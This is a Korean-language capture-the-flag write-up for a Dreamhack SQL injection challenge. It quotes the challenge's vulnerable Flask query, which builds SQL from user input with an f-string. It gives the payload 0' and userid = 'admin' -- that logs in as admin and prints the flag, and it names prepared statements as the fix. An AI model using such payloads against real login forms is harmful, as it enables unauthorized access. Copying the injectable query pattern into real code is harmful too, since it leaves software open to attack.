# [Dreamhack] simple_sqli_chatgpt
 
| 항목 | 내용 |
|---|---|
| 플랫폼 | Dreamhack Wargame |
| 카테고리 | Web / SQL Injection |
| 난이도 | Bronze 2 |
 
## 문제 분석
<!-- 문제가 뭘 요구하는지 + 주어진 소스의 핵심 쿼리 -->
```python
userlevel = request.form.get('userlevel')
        res = query_db(f"select * from users where userlevel='{userlevel}'")
```
문제에서 주어진 코드를 보고 취약점을 찾아 FLAG를 찾으면 되는 간단한 문제이다.

```python
if res:
            userid = res[0]
            userlevel = res[2]
            print(userid, userlevel)
            if userid == 'admin' and userlevel == 0:
                return f'hello {userid} flag is {FLAG}'
            return f'<script>alert("hello {userid}");history.go(-1);</script>'
        return '<script>alert("wrong");history.go(-1);</script>'
```
admin으로 로그인을 성공하면 바로 플래그 값을 출력하는 문장을 반환한다.

## 취약점
<!-- 어디가 왜 취약한지 한 줄 -->
사용자가 입력한 페이로드가 그대로 들어가서 sql 쿼리문으로 사용되고 있으므로 sqli취약점을 갖고있다.
그것 뿐만 아니라 app.py파일안에 데이터베이스의 구조, 어떤 데이터가 들어가 있는지 전부 써져 있기 때문에 어떤 사용자들이 있는지 그 사용자의 id와 level 전부 다 파악할 수 있다.
## 풀이 과정
<!-- 실제로 시도한 것 — 삽질 포함! (예: '로 안 돼서 "로 바꿈) -->
```python
db.execute(f'insert into users(userid, userpassword, userlevel) values ("guest", "guest", 0), ("admin", "{binascii.hexlify(os.urandom(16)).decode("utf8")}", 0);')
```
DB에 추가된 데이터를 살펴보면 guest와 admin모두 같은 userlevel을 가지고 있다.
따라서 
```python
userlevel = request.form.get('userlevel')
        res = query_db(f"select * from users where userlevel='{userlevel}'")
```
쿼리문에 userid의 조건만 추가한다면 플래그가 출력될거라 생각하여 바로 페이로드를 작성하여 플래그를 얻어내었다.

## 페이로드
```
0' and userid = 'admin' --
```
 
## 원리
<!-- 왜 이게 통했는지, 본인 말로 -->
단순히 레벨만 입력하면 db에 저장된 순서때문에 admin의 level도 0으로 같지만 guest로 로그인이 되어버린다.
0'으로 따옴표를 닫고, where절에 조건을 추가함으로 admin계정으로 로그인이 가능하다.
## 대응 방안
<!-- 어떻게 막나 (예: Prepared Statement / 파라미터 바인딩) -->
Prepared Statement
## 배운 점
<!-- 이 문제에서 얻은 것 -->
- 플래그 조건을 먼저 찾는다.